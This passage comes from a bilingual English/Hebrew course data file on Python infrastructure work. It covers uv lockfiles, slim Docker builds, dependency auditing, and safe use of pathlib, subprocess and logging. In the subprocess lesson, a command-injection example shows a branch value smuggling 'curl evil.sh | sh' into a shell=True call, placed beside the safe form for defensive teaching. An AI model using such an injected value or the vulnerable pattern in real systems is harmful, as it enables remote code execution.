<p><strong>Scan dependencies for CVEs</strong> on every PR and nightly (new advisories appear for old pins):</p>
<pre>$ uv export --frozen --no-dev --format requirements-txt &gt; /tmp/req.txt
$ uvx pip-audit -r /tmp/req.txt --strict
Found 1 known vulnerability in 1 package
Name     Version ID                  Fix Versions
-------- ------- ------------------- ------------
jinja2   3.1.3   GHSA-h75v-3vvj-5mfj 3.1.4</pre>
<p>pip-audit uses the PyPI/OSV advisory data. Pair it with an image scanner (Trivy, Grype) for OS packages, and an SBOM (see <a href="#/lesson/staff-supply-chain">supply chain</a>).</p>`,
        he: `<pre># syntax=docker/dockerfile:1
FROM python:3.13-slim AS build
COPY --from=ghcr.io/astral-sh/uv:0.9 /uv /uvx /bin/      # pin the uv version you tested
ENV UV_COMPILE_BYTECODE=1 UV_LINK_MODE=copy UV_PYTHON_DOWNLOADS=never
WORKDIR /app
# 1) dependencies only: this layer is cached until uv.lock changes
RUN --mount=type=cache,target=/root/.cache/uv \\
    --mount=type=bind,source=uv.lock,target=uv.lock \\
    --mount=type=bind,source=pyproject.toml,target=pyproject.toml \\
    uv sync --frozen --no-dev --no-install-project
# 2) then the code (changes often, cheap layer)
COPY . .
RUN --mount=type=cache,target=/root/.cache/uv uv sync --frozen --no-dev

FROM python:3.13-slim
RUN useradd --uid 10001 --create-home app
COPY --from=build --chown=app:app /app /app
ENV PATH="/app/.venv/bin:$PATH" PYTHONUNBUFFERED=1
USER 10001
WORKDIR /app
CMD ["python", "-m", "deployer"]          # exec form: Python gets SIGTERM directly</pre>
<table>
<tr><th>בסיס</th><th>גודל משוער</th><th>יתרון</th><th>שים לב</th></tr>
<tr><td><code>python:3.13</code></td><td>~1 GB</td><td>כולל קומפיילרים</td><td>שטח תקיפה ענק; רק כשלב build</td></tr>
<tr><td><code>python:3.13-slim</code></td><td>~120-150 MB</td><td>glibc, wheels של manylinux פשוט עובדים. בחירת ברירת המחדל.</td><td>אין קומפיילרים (וזו בדיוק הכוונה)</td></tr>
<tr><td><code>python:3.13-alpine</code></td><td>~50 MB</td><td>קטן לאפליקציות של Python טהור</td><td>musl: wheels חסרים מתקמפלים מהמקור; builds איטיים יותר</td></tr>
<tr><td>distroless (<code>gcr.io/distroless/python3-debian12</code>)</td><td>~50-60 MB</td><td>אין shell, אין package manager</td><td>גרסת ה-Python היא של Debian (3.11 ב-bookworm): ה-venv חייב להיבנות לאותה גרסה</td></tr>
</table>
<p><strong>סורקים את התלויות ל-CVEs</strong> בכל PR וגם בלילה (advisories חדשים מתפרסמים על גרסאות ישנות שנעולות אצלך):</p>
<pre>$ uv export --frozen --no-dev --format requirements-txt &gt; /tmp/req.txt
$ uvx pip-audit -r /tmp/req.txt --strict
Found 1 known vulnerability in 1 package
Name     Version ID                  Fix Versions
-------- ------- ------------------- ------------
jinja2   3.1.3   GHSA-h75v-3vvj-5mfj 3.1.4</pre>
<p>pip-audit משתמש במידע ה-advisories של PyPI ו-OSV. שלב אותו עם סורק images (Trivy, Grype) לחבילות של מערכת ההפעלה, ועם SBOM (ראה <a href="#/lesson/staff-supply-chain">supply chain</a>).</p>`
      }
    }
  ],
  diagram: "pyproject.toml (intent: ranges)\n      │  uv lock  (resolve ONCE)\n      ▼\nuv.lock (reality: exact versions + sha256 of every wheel)   <- committed\n      │  uv sync --locked / --frozen   (no resolution)\n      ├──▶ laptop .venv\n      ├──▶ CI .venv   ──▶ tests, mypy, pip-audit\n      └──▶ Docker build stage (slim, glibc wheels) ──▶ image digest sha256:ab12..\n                                                        │ promote the SAME digest\n                                                        ▼\n                                               staging  ──▶  prod",
  handsOn: [
    { cmd: `python -c "import sys; print(sys.executable, sys.prefix != sys.base_prefix)"; python -m pip --version`, what: { en: "Which interpreter am I running, am I in a venv, and which pip belongs to it?", he: "איזה interpreter רץ, האם אני בתוך venv, ואיזה pip שייך לו?" } },
    { cmd: `python -m venv /tmp/v && cat /tmp/v/pyvenv.cfg && ls -l /tmp/v/bin/python`, what: { en: "See that a venv is just a config file, a symlink and an empty site-packages.", he: "תראה ש-venv הוא רק קובץ config, symlink ו-site-packages ריק." } },
    { cmd: `uv init demo && cd demo && uv add httpx && uv tree && head -30 uv.lock`, what: { en: "Create a project, add a dependency, and read the lock: exact versions and hashes for the whole tree.", he: "צור פרויקט, הוסף תלות, וקרא את ה-lock: גרסאות מדויקות ו-hashes לכל העץ." } },
    { cmd: `python -m pip download numpy --no-deps --only-binary=:all: --platform musllinux_1_2_x86_64 --python-version 3.13 -d /tmp/w && ls /tmp/w`, what: { en: "Check whether a package ships a musllinux wheel for your Python before you choose Alpine.", he: "בדוק אם חבילה מפרסמת wheel של musllinux לגרסת ה-Python שלך לפני שאתה בוחר ב-Alpine." } },
    { cmd: `uv export --frozen --format requirements-txt > /tmp/req.txt && uvx pip-audit -r /tmp/req.txt`, what: { en: "Scan the locked dependency set for known vulnerabilities.", he: "סרוק את סט התלויות הנעול לחולשות ידועות." } }
  ],
  mnemonic: {
    en: "Range in pyproject, pin in the lock, sync frozen, build slim, promote the digest, audit nightly.",
    he: "טווח ב-pyproject, נעילה ב-lock, sync frozen, build על slim, מקדמים את ה-digest, audit כל לילה."
  },
  pitfalls: [
    { en: "Pinning only direct dependencies in requirements.txt. Transitive ones float, and a rebuild weeks later pulls a new major version: ImportError in prod while laptops with old venvs work fine.", he: "לנעול רק תלויות ישירות ב-requirements.txt. התלויות הטרנזיטיביות צפות, ו-build מחדש אחרי כמה שבועות מושך גרסת major חדשה: ImportError בפרודקשן, בזמן שלפטופים עם venvs ישנים עובדים מצוין." },
    { en: "Rolling back by rebuilding the old commit. Without a lock, the old commit resolves today's versions and breaks the same way; roll back to the previous image digest instead.", he: "rollback על ידי build מחדש של ה-commit הישן. בלי lock, ה-commit הישן פותר את הגרסאות של היום ונשבר באותה דרך; עשה rollback ל-digest של ה-image הקודם." },
    { en: "Choosing Alpine to save 70 MB, then compiling numpy/cryptography/grpcio from source for 20 minutes per build, with a different libc in prod than in your tests.", he: "לבחור ב-Alpine כדי לחסוך 70 MB, ואז לקמפל numpy, cryptography ו-grpcio מהמקור 20 דקות בכל build, עם libc שונה בפרודקשן ממה שבבדיקות." },
    { en: "Using --extra-index-url for internal packages: public PyPI can serve a higher-versioned package with the same name (dependency confusion).", he: "שימוש ב---extra-index-url לחבילות פנימיות: PyPI הציבורי יכול להגיש חבילה עם אותו שם וגרסה גבוהה יותר (dependency confusion)." }
  ],
  interview: [
    {
      q: { en: "A service works on every laptop but fails in the freshly built container with ImportError. Walk through your diagnosis and the long-term fix.", he: "שירות עובד על כל לפטופ אבל נכשל ב-container שנבנה עכשיו עם ImportError. תאר את האבחון ואת הפתרון לטווח הארוך." },
      a: { en: "First mitigate: roll back to the previous image digest (not a rebuild). Then diff environments: run pip freeze (or uv pip list) in the old image, the new image and a laptop; the culprit is usually a transitive package that jumped a major version, e.g. Werkzeug 3 under Flask 2.2. Also check interpreter version and platform (python:3.12 vs 3.13 base tags, Alpine vs Debian). Short term: add a constraint (Werkzeug<3) or upgrade the parent. Long term: commit a full lockfile with hashes (uv.lock or pip-compile --generate-hashes), install with uv sync --frozen in Docker and --locked in CI, pin the base image by digest, build once and promote the same image digest through environments, and move upgrades into Renovate/Dependabot PRs that run tests.", he: "קודם מקטינים נזק: rollback ל-digest של ה-image הקודם (לא build מחדש). אחר כך משווים סביבות: מריצים pip freeze (או uv pip list) ב-image הישן, ב-image החדש ובלפטופ; האשם הוא בדרך כלל חבילה טרנזיטיבית שקפצה גרסת major, למשל Werkzeug 3 מתחת ל-Flask 2.2. בודקים גם את גרסת ה-interpreter והפלטפורמה (python:3.12 מול 3.13 ב-tag של הבסיס, Alpine מול Debian). לטווח קצר: מוסיפים constraint (Werkzeug<3) או משדרגים את החבילה האב. לטווח ארוך: commit ל-lockfile מלא עם hashes (uv.lock או pip-compile --generate-hashes), התקנה עם uv sync --frozen ב-Docker ועם הדגל --locked ב-CI, נעילת ה-image הבסיסי לפי digest, build פעם אחת וקידום של אותו digest בין הסביבות, והעברת שדרוגים ל-PRs של Renovate/Dependabot שמריצים בדיקות." }
    },
    {
      q: { en: "Why do Python images based on Alpine often build slower and end up bigger than slim images?", he: "למה images של Python על בסיס Alpine נבנים לעתים קרובות לאט יותר ויוצאים גדולים יותר מ-images של slim?" },
      a: { en: "Most compiled packages publish manylinux wheels built against glibc. Alpine uses musl, so pip needs musllinux wheels; when a package or version lacks one, pip falls back to the sdist and compiles it, which requires installing gcc, headers and libraries (often left in the image), takes minutes per package, and produces binaries built differently from what upstream tested. Coverage of musllinux wheels has improved a lot, but slim (Debian, glibc) remains the safe default; use multi-stage builds and distroless if size matters.", he: "רוב החבילות המקומפלות מפרסמות wheels של manylinux שנבנו מול glibc. Alpine משתמש ב-musl, אז pip צריך wheels של musllinux; כשלחבילה או לגרסה אין כזה, pip נופל ל-sdist ומקמפל אותו, וזה דורש להתקין gcc, headers וספריות (שלעתים קרובות נשארים ב-image), לוקח דקות לכל חבילה, ומייצר בינאריים שנבנו אחרת ממה שה-upstream בדק. הכיסוי של wheels ל-musllinux השתפר מאוד, אבל slim (Debian, glibc) נשאר ברירת המחדל הבטוחה; אם הגודל חשוב, משתמשים ב-multi-stage builds וב-distroless." }
    }
  ],
  quiz: [
    {
      q: { en: "What is the difference between uv sync --locked and uv sync --frozen?", he: "מה ההבדל בין uv sync --locked לבין uv sync --frozen?" },
      options: [ { en: "No difference", he: "אין הבדל" }, { en: "--locked errors if uv.lock is stale vs pyproject; --frozen uses uv.lock as-is without checking", he: "--locked נכשל אם uv.lock לא מעודכן ביחס ל-pyproject; --frozen משתמש ב-uv.lock כמו שהוא בלי לבדוק" }, { en: "--frozen upgrades all packages", he: "--frozen משדרג את כל החבילות" }, { en: "--locked skips dev dependencies", he: "--locked מדלג על תלויות dev" } ],
      answer: 1,
      explain: { en: "Both avoid re-resolution. --locked is the CI guard against a forgotten lock update; --frozen is for builds where only the lock is present.", he: "שניהם נמנעים מפתרון מחדש. --locked הוא השומר ב-CI מפני עדכון lock שנשכח; --frozen מיועד ל-builds שבהם יש רק את ה-lock." }
    },
    {
      q: { en: "A wheel is named cryptography-43.0.1-cp39-abi3-manylinux_2_28_x86_64.whl. Where will pip refuse it?", he: "ל-wheel קוראים cryptography-43.0.1-cp39-abi3-manylinux_2_28_x86_64.whl. איפה pip יסרב להתקין אותו?" },
      options: [ { en: "Debian 12 with Python 3.12", he: "Debian 12 עם Python 3.12" }, { en: "Alpine 3.20 (musl)", he: "Alpine 3.20 (musl)" }, { en: "Ubuntu 24.04 with Python 3.13", he: "Ubuntu 24.04 עם Python 3.13" }, { en: "Amazon Linux 2023 x86_64", he: "Amazon Linux 2023 x86_64" } ],
      answer: 1,
      explain: { en: "manylinux wheels need glibc (here >= 2.28). Alpine uses musl and needs a musllinux wheel, or it compiles from the sdist. abi3 means the stable ABI: it works on CPython 3.9 and newer.", he: "wheels של manylinux צריכים glibc (כאן 2.28 ומעלה). Alpine משתמש ב-musl וצריך wheel של musllinux, אחרת הוא מקמפל מה-sdist. abi3 פירושו ה-ABI היציב: עובד על CPython 3.9 ומעלה." }
    },
    {
      q: { en: "Prod broke after a rebuild because a transitive dependency released a new major. What is the fastest safe mitigation?", he: "פרודקשן נשבר אחרי build מחדש כי תלות טרנזיטיבית שחררה major חדש. מה המיטיגציה המהירה והבטוחה ביותר?" },
      options: [ { en: "Rebuild the previous git commit and deploy it", he: "לבנות מחדש את ה-commit הקודם ולפרוס אותו" }, { en: "Redeploy the previous image by digest", he: "לפרוס מחדש את ה-image הקודם לפי digest" }, { en: "pip install the old version inside the running pods", he: "להריץ pip install לגרסה הישנה בתוך ה-Pods שרצים" }, { en: "Restart the pods", he: "לעשות restart ל-Pods" } ],
      answer: 1,
      explain: { en: "The old image contains the old, working dependency set. Rebuilding the old commit re-resolves today's versions and fails the same way; patching live pods is lost on the next restart.", he: "ה-image הישן מכיל את סט התלויות הישן שעובד. build מחדש של ה-commit הישן פותר את הגרסאות של היום ונכשל באותה דרך; תיקון של Pods חיים נעלם ב-restart הבא." }
    }
  ],
  related: ["staff-supply-chain", "py-typing-validation", "py-stdlib-for-infra", "py-production-services", "python-infra-toolbox", "python-web-frameworks"]
});

INFRA.glossary.push({ term: "venv", track: "python", def: { en: "A Python virtual environment: a directory with its own site-packages and a link to a base interpreter, isolating a project's dependencies.", he: "סביבה וירטואלית של Python: תיקייה עם site-packages משלה וקישור ל-interpreter בסיסי, שמבודדת את התלויות של פרויקט." }, lesson: "py-packaging-envs", aliases: ["virtualenv", "virtual environment", ".venv"] });
INFRA.glossary.push({ term: "Wheel", track: "python", def: { en: "A pre-built Python package (.whl zip) whose filename tags (cp312, manylinux_2_17_x86_64) declare which interpreters and platforms it runs on; installs without compiling.", he: "חבילת Python בנויה מראש (קובץ zip עם סיומת .whl) שתגיות השם שלה (cp312, manylinux_2_17_x86_64) מצהירות על אילו interpreters ופלטפורמות היא רצה; מותקנת בלי קומפילציה." }, lesson: "py-packaging-envs", aliases: ["wheels", "sdist", ".whl"] });
INFRA.glossary.push({ term: "manylinux", track: "python", def: { en: "The wheel platform tag for glibc-based Linux (PEP 600); Alpine's musl needs musllinux wheels instead (PEP 656).", he: "תגית הפלטפורמה של wheels ל-Linux מבוסס glibc (PEP 600); musl של Alpine צריך במקום זה wheels של musllinux (PEP 656)." }, lesson: "py-packaging-envs", aliases: ["musllinux"] });
INFRA.glossary.push({ term: "uv", track: "python", def: { en: "Astral's Rust-based Python package and project manager: resolver, installer, venv and Python version manager, with a universal uv.lock lockfile.", he: "מנהל החבילות והפרויקטים של Astral ל-Python, כתוב ב-Rust: resolver, installer, ניהול venv וגרסאות Python, עם lockfile אוניברסלי בשם uv.lock." }, lesson: "py-packaging-envs", aliases: ["uv.lock", "uvx"] });
INFRA.glossary.push({ term: "pyproject.toml", track: "python", def: { en: "The standard Python project file: [project] metadata and dependencies (PEP 621), build backend (PEP 517/518) and tool settings.", he: "קובץ הפרויקט הסטנדרטי של Python: metadata ותלויות תחת [project] (PEP 621), build backend (PEP 517/518) והגדרות של כלים." }, lesson: "py-packaging-envs" });

INFRA.lessons.push({
  id: "py-stdlib-for-infra",
  track: "python",
  order: 5,
  icon: "🧰",
  level: 2,
  minutes: 18,
  title: { en: "The Standard Library You Actually Use in Infra Work", he: "הספרייה הסטנדרטית שבאמת משתמשים בה בעבודת תשתיות" },
  tldr: {
    en: "Before you pip install anything for a script: pathlib for files, subprocess.run with a list, check=True and a timeout, argparse for CLIs, logging (never print) configured once at the entry point, tomllib/json for config, tz-aware UTC datetimes, concurrent.futures for parallel SSH/HTTP calls, and a SIGTERM handler so Kubernetes can stop you gracefully.",
    he: "לפני שאתה מתקין משהו עם pip בשביל סקריפט: pathlib לקבצים, subprocess.run עם list, check=True ו-timeout, argparse ל-CLIs, logging (אף פעם לא print) שמוגדר פעם אחת בנקודת הכניסה, tomllib/json ל-config, תאריכים ב-UTC עם timezone, concurrent.futures לקריאות SSH ו-HTTP במקביל, ו-handler ל-SIGTERM כדי ש-Kubernetes יוכל לעצור אותך בצורה מסודרת."
  },
  analogy: {
    en: "The standard library is the toolbox that comes bolted into every truck in the fleet. It is not the fanciest set, but it is on every machine, every bastion host and every container, with no network access needed. Senior engineers know which drawer holds what, so the 2 a.m. fix script runs on the first try instead of failing on 'ModuleNotFoundError: No module named requests'.",
    he: "הספרייה הסטנדרטית היא ארגז הכלים שמוברג לכל משאית בצי. זה לא הסט הכי מפואר, אבל הוא נמצא בכל מכונה, בכל bastion ובכל container, בלי צורך ברשת. מהנדסים בכירים יודעים מה יש בכל מגירה, ולכן סקריפט התיקון של 2 בלילה רץ בניסיון הראשון ולא נופל על 'ModuleNotFoundError: No module named requests'."
  },
  sections: [
    {
      h: { en: "pathlib, shutil, tempfile: files without string surgery", he: "pathlib, shutil, tempfile: קבצים בלי ניתוחי מחרוזות" },
      body: {
        en: `<pre>from pathlib import Path
import shutil, tempfile, os, sys, time

base = Path("/var/lib/myapp")
cfg = base / "conf" / "app.toml"           # / joins paths, works on Windows too
cfg.parent.mkdir(parents=True, exist_ok=True)
text = cfg.read_text(encoding="utf-8") if cfg.exists() else ""

old_logs = [p for p in Path("/var/log/myapp").glob("*.log.*")
            if p.stat().st_mtime &lt; time.time() - 7 * 86400]
for p in old_logs:
    p.unlink(missing_ok=True)

usage = shutil.disk_usage("/")               # total, used, free in bytes
if usage.free / usage.total &lt; 0.10:
    log.warning("disk %.0f%% free", 100 * usage.free / usage.total)
kubectl = shutil.which("kubectl") or sys.exit("kubectl not on PATH")
shutil.copytree("templates", out_dir, dirs_exist_ok=True)
shutil.make_archive("/tmp/backup-2026-11-22", "gztar", root_dir=base)

with tempfile.TemporaryDirectory(prefix="render-") as tmp:   # removed on exit, even on error
    work = Path(tmp) / "manifest.yaml"
    work.write_text(rendered)</pre>
<ul>
<li>Write config files atomically: write a temp file in the <em>same directory</em>, <code>fsync</code>, then <code>os.replace(tmp, target)</code> (atomic rename on POSIX). Readers never see half a file.</li>
<li>Always pass <code>encoding="utf-8"</code>: the default depends on the locale (and is cp1252 on many Windows boxes until UTF-8 mode becomes default in 3.15).</li>
<li><code>Path.glob("**/*.py")</code> / <code>rglob</code> walk recursively; on a directory with millions of files prefer <code>os.scandir</code> (it yields entries without a <code>stat</code> per file).</li>
</ul>`,
        he: `<pre>from pathlib import Path
import shutil, tempfile, os, sys, time

base = Path("/var/lib/myapp")
cfg = base / "conf" / "app.toml"           # / joins paths, works on Windows too
cfg.parent.mkdir(parents=True, exist_ok=True)
text = cfg.read_text(encoding="utf-8") if cfg.exists() else ""

old_logs = [p for p in Path("/var/log/myapp").glob("*.log.*")
            if p.stat().st_mtime &lt; time.time() - 7 * 86400]
for p in old_logs:
    p.unlink(missing_ok=True)

usage = shutil.disk_usage("/")               # total, used, free in bytes
if usage.free / usage.total &lt; 0.10:
    log.warning("disk %.0f%% free", 100 * usage.free / usage.total)
kubectl = shutil.which("kubectl") or sys.exit("kubectl not on PATH")
shutil.copytree("templates", out_dir, dirs_exist_ok=True)
shutil.make_archive("/tmp/backup-2026-11-22", "gztar", root_dir=base)

with tempfile.TemporaryDirectory(prefix="render-") as tmp:   # removed on exit, even on error
    work = Path(tmp) / "manifest.yaml"
    work.write_text(rendered)</pre>
<ul>
<li>כותבים קבצי config בצורה אטומית: קובץ זמני ב-<em>אותה תיקייה</em>, <code>fsync</code>, ואז <code>os.replace(tmp, target)</code> (rename אטומי ב-POSIX). קוראים אף פעם לא רואים חצי קובץ.</li>
<li>תמיד מעבירים <code>encoding="utf-8"</code>: ברירת המחדל תלויה ב-locale (והיא cp1252 בהרבה מכונות Windows, עד ש-UTF-8 mode יהפוך לברירת מחדל ב-3.15).</li>
<li><code>Path.glob("**/*.py")</code> ו-<code>rglob</code> עוברים רקורסיבית; בתיקייה עם מיליוני קבצים עדיף <code>os.scandir</code> (הוא מחזיר רשומות בלי <code>stat</code> לכל קובץ).</li>
</ul>`
      }
    },
    {
      h: { en: "subprocess.run safely", he: "subprocess.run בצורה בטוחה" },
      body: {
        en: `<pre>import subprocess, json

res = subprocess.run(
    ["kubectl", "get", "pods", "-n", ns, "-o", "json"],   # a LIST: no shell, no quoting bugs
    check=True,              # non-zero exit -&gt; CalledProcessError (don't ignore failures)
    capture_output=True,     # stdout/stderr captured instead of inherited
    text=True,               # str instead of bytes (decoded as UTF-8 in UTF-8 locales)
    timeout=30,              # child is killed and TimeoutExpired raised after 30 s
    env={**os.environ, "KUBECONFIG": kubeconfig},
)
pods = json.loads(res.stdout)

try:
    subprocess.run(["systemctl", "restart", unit], check=True, capture_output=True, text=True, timeout=60)
except subprocess.CalledProcessError as e:
    log.error("restart %s failed rc=%d stderr=%s", unit, e.returncode, e.stderr.strip())
    raise
except subprocess.TimeoutExpired:
    log.error("restart %s hung for 60s", unit)
    raise</pre>
<p><strong>Never <code>shell=True</code> with anything that came from a user, a ticket, an API or a filename.</strong></p>
<pre>branch = request.args["branch"]                 # "main; curl evil.sh | sh"
subprocess.run(f"git checkout {branch}", shell=True)        # remote code execution
subprocess.run(["git", "checkout", "--", branch], check=True)  # safe: one argv element</pre>
<ul>
<li>If you truly need a shell (pipes, globs), build it with <code>shlex.quote()</code> for each value, or better, do the pipe in Python.</li>
<li><code>os.system</code> and <code>os.popen</code>: no timeout, no error handling, always a shell. Replace them.</li>
<li>Huge output: <code>capture_output=True</code> buffers everything in RAM. For streaming use <code>subprocess.Popen(..., stdout=PIPE)</code> and iterate <code>proc.stdout</code> line by line.</li>
<li>No <code>timeout</code> means a hung <code>ssh</code> or <code>terraform</code> blocks your cron job forever, and the next run starts on top of it.</li>
</ul>`,
        he: `<pre>import subprocess, json

res = subprocess.run(
    ["kubectl", "get", "pods", "-n", ns, "-o", "json"],   # a LIST: no shell, no quoting bugs
    check=True,              # non-zero exit -&gt; CalledProcessError (don't ignore failures)
    capture_output=True,     # stdout/stderr captured instead of inherited
    text=True,               # str instead of bytes (decoded as UTF-8 in UTF-8 locales)
    timeout=30,              # child is killed and TimeoutExpired raised after 30 s
    env={**os.environ, "KUBECONFIG": kubeconfig},
)
pods = json.loads(res.stdout)

try:
    subprocess.run(["systemctl", "restart", unit], check=True, capture_output=True, text=True, timeout=60)
except subprocess.CalledProcessError as e:
    log.error("restart %s failed rc=%d stderr=%s", unit, e.returncode, e.stderr.strip())
    raise
except subprocess.TimeoutExpired:
    log.error("restart %s hung for 60s", unit)
    raise</pre>
<p><strong>אף פעם לא <code>shell=True</code> עם משהו שהגיע ממשתמש, מ-ticket, מ-API או משם של קובץ.</strong></p>
<pre>branch = request.args["branch"]                 # "main; curl evil.sh | sh"
subprocess.run(f"git checkout {branch}", shell=True)        # remote code execution
subprocess.run(["git", "checkout", "--", branch], check=True)  # safe: one argv element</pre>
<ul>
<li>אם באמת צריך shell (pipes, globs), בנה אותו עם <code>shlex.quote()</code> לכל ערך, או עדיף, עשה את ה-pipe ב-Python.</li>
<li><code>os.system</code> ו-<code>os.popen</code>: בלי timeout, בלי טיפול בשגיאות, תמיד shell. תחליף אותם.</li>
<li>פלט ענק: <code>capture_output=True</code> שומר הכל ב-RAM. ל-streaming השתמש ב-<code>subprocess.Popen(..., stdout=PIPE)</code> ועבור על <code>proc.stdout</code> שורה אחרי שורה.</li>
<li>בלי <code>timeout</code>, <code>ssh</code> או <code>terraform</code> שנתקעו חוסמים את ה-cron job לנצח, והריצה הבאה מתחילה מעליהם.</li>
</ul>`
      }
    },
    {
      h: { en: "CLIs, logging and config: argparse, logging, json, tomllib, datetime", he: "CLIs, logging ו-config: argparse, logging, json, tomllib, datetime" },
      body: {
        en: `<pre>import argparse, logging, json, os, sys, tomllib
from datetime import datetime, timezone, timedelta

log = logging.getLogger(__name__)            # module logger: "myapp.rotate"

class JsonFormatter(logging.Formatter):
    def format(self, r):
        doc = {"ts": datetime.fromtimestamp(r.created, timezone.utc).isoformat(),
               "level": r.levelname, "logger": r.name, "msg": r.getMessage()}
        if r.exc_info:
            doc["exc"] = self.formatException(r.exc_info)
        return json.dumps(doc)

def main(argv=None) -&gt; int:
    p = argparse.ArgumentParser(description="Rotate stale access keys")
    p.add_argument("--config", type=Path, default=Path("/etc/rotate.toml"))
    p.add_argument("--max-age-days", type=int, default=int(os.getenv("MAX_AGE_DAYS", "90")))
    p.add_argument("--dry-run", action="store_true")
    p.add_argument("-v", "--verbose", action="count", default=0)
    args = p.parse_args(argv)

    h = logging.StreamHandler(sys.stdout)                 # containers: log to stdout
    h.setFormatter(JsonFormatter())
    logging.basicConfig(level=logging.DEBUG if args.verbose else logging.INFO, handlers=[h])

    with args.config.open("rb") as f:                     # tomllib needs binary mode
        cfg = tomllib.load(f)
    cutoff = datetime.now(timezone.utc) - timedelta(days=args.max_age_days)
    log.info("rotating keys older than %s dry_run=%s", cutoff.isoformat(), args.dry_run)
    try:
        ...
    except Exception:
        log.exception("rotation failed")                  # logs the traceback
        return 1
    return 0

if __name__ == "__main__":
    sys.exit(main())</pre>
<ul>
<li><strong>Logging rules:</strong> libraries call <code>logging.getLogger(__name__)</code> and never configure handlers; only the entry point configures, once. The dotted name forms a hierarchy (<code>myapp.db</code> propagates to <code>myapp</code> and the root), so you can set <code>logging.getLogger("botocore").setLevel(logging.WARNING)</code> to silence noise. Use lazy formatting <code>log.info("x=%s", x)</code>, not f-strings, so disabled levels cost nothing.</li>
<li><code>print</code> has no level, no timestamp, no logger name, is block-buffered when stdout is a pipe (set <code>PYTHONUNBUFFERED=1</code> in containers) and can't be filtered. Structured JSON logs are covered in <a href="#/lesson/py-production-services">Python services in production</a>; libraries like structlog or python-json-logger save writing the formatter.</li>
<li><strong>Config:</strong> <code>tomllib</code> (3.11+) reads TOML, read-only; <code>json.dumps(obj, default=str)</code> serializes datetimes/Decimals lazily but lossy; pick explicit encoders for contracts. Big integers and floats: see <a href="#/lesson/pr-encoding-serialization">encoding and serialization</a>.</li>
<li><strong>Time:</strong> always <code>datetime.now(timezone.utc)</code>. <code>datetime.utcnow()</code> returns a <em>naive</em> datetime and is deprecated since 3.12. Use <code>zoneinfo.ZoneInfo("Asia/Jerusalem")</code> only for display. <code>datetime.fromisoformat("2026-11-22T10:00:00Z")</code> accepts the <code>Z</code> since 3.11. Details in <a href="#/lesson/pr-time-timestamps">time and timestamps</a>.</li>
<li>For bigger CLIs, <strong>typer</strong> (type hints become options) or <strong>click</strong>; argparse wins when the script must run with zero dependencies on a bastion.</li>
</ul>`,
        he: `<pre>import argparse, logging, json, os, sys, tomllib
from datetime import datetime, timezone, timedelta

log = logging.getLogger(__name__)            # module logger: "myapp.rotate"

class JsonFormatter(logging.Formatter):
    def format(self, r):
        doc = {"ts": datetime.fromtimestamp(r.created, timezone.utc).isoformat(),
               "level": r.levelname, "logger": r.name, "msg": r.getMessage()}
        if r.exc_info:
            doc["exc"] = self.formatException(r.exc_info)
        return json.dumps(doc)

def main(argv=None) -&gt; int:
    p = argparse.ArgumentParser(description="Rotate stale access keys")
    p.add_argument("--config", type=Path, default=Path("/etc/rotate.toml"))
    p.add_argument("--max-age-days", type=int, default=int(os.getenv("MAX_AGE_DAYS", "90")))
    p.add_argument("--dry-run", action="store_true")
    p.add_argument("-v", "--verbose", action="count", default=0)
    args = p.parse_args(argv)

    h = logging.StreamHandler(sys.stdout)                 # containers: log to stdout
    h.setFormatter(JsonFormatter())
    logging.basicConfig(level=logging.DEBUG if args.verbose else logging.INFO, handlers=[h])

    with args.config.open("rb") as f:                     # tomllib needs binary mode
        cfg = tomllib.load(f)
    cutoff = datetime.now(timezone.utc) - timedelta(days=args.max_age_days)
    log.info("rotating keys older than %s dry_run=%s", cutoff.isoformat(), args.dry_run)
    try:
        ...
    except Exception:
        log.exception("rotation failed")                  # logs the traceback
        return 1
    return 0

if __name__ == "__main__":
    sys.exit(main())</pre>
<ul>
<li><strong>כללי logging:</strong> ספריות קוראות ל-<code>logging.getLogger(__name__)</code> ואף פעם לא מגדירות handlers; רק נקודת הכניסה מגדירה, פעם אחת. השם עם הנקודות יוצר היררכיה (<code>myapp.db</code> מעביר הלאה ל-<code>myapp</code> ול-root), כך שאפשר להריץ <code>logging.getLogger("botocore").setLevel(logging.WARNING)</code> כדי להשתיק רעש. משתמשים בפורמט עצל, <code>log.info("x=%s", x)</code>, ולא ב-f-strings, כדי שרמות כבויות לא יעלו כלום.</li>
<li>ל-<code>print</code> אין רמה, אין timestamp ואין שם logger, הוא עובר ל-buffering בבלוקים כש-stdout הוא pipe (ב-containers קובעים <code>PYTHONUNBUFFERED=1</code>), ואי אפשר לסנן אותו. לוגים מובנים ב-JSON מכוסים בשיעור על <a href="#/lesson/py-production-services">שירותי Python בפרודקשן</a>; ספריות כמו structlog או python-json-logger חוסכות את כתיבת ה-formatter.</li>
<li><strong>Config:</strong> <code>tomllib</code> (מגרסה 3.11) קורא TOML, לקריאה בלבד; <code>json.dumps(obj, default=str)</code> מסדר datetimes ו-Decimals בדרך עצלה אבל עם איבוד מידע; לחוזים בחר encoders מפורשים. מספרים גדולים ו-floats: ראה <a href="#/lesson/pr-encoding-serialization">encoding ו-serialization</a>.</li>
<li><strong>זמן:</strong> תמיד <code>datetime.now(timezone.utc)</code>. <code>datetime.utcnow()</code> מחזיר datetime <em>נאיבי</em> (בלי timezone) והוא deprecated מגרסה 3.12. <code>zoneinfo.ZoneInfo("Asia/Jerusalem")</code> רק לתצוגה. <code>datetime.fromisoformat("2026-11-22T10:00:00Z")</code> מקבל את ה-<code>Z</code> מגרסה 3.11. פרטים בשיעור על <a href="#/lesson/pr-time-timestamps">זמן ו-timestamps</a>.</li>
<li>ל-CLIs גדולים יותר: <strong>typer</strong> (ה-type hints הופכים לאפשרויות) או <strong>click</strong>; argparse מנצח כשהסקריפט חייב לרוץ בלי שום תלות על bastion.</li>
</ul>`
      }
    },
    {
      h: { en: "concurrent.futures: 200 hosts in 20 seconds instead of 10 minutes", he: "concurrent.futures: 200 שרתים ב-20 שניות במקום 10 דקות" },
      body: {
        en: `<p>Checking 200 hosts over SSH or HTTP at 3 s each is 10 minutes sequentially. The work is IO-bound (waiting on the network), so threads parallelize it fine despite the GIL (it is released while blocked on sockets).</p>
<pre>from concurrent.futures import ThreadPoolExecutor, as_completed
import subprocess

def check(host: str) -&gt; tuple[str, str]:
    r = subprocess.run(["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=5", host,
                        "systemctl is-active nginx"],
                       capture_output=True, text=True, timeout=15)
    return host, r.stdout.strip() or r.stderr.strip()

results, failures = {}, {}
with ThreadPoolExecutor(max_workers=32) as pool:       # bounded: don't open 200 SSH sessions at once
    futs = {pool.submit(check, h): h for h in hosts}   # pass args, not a lambda (late binding!)
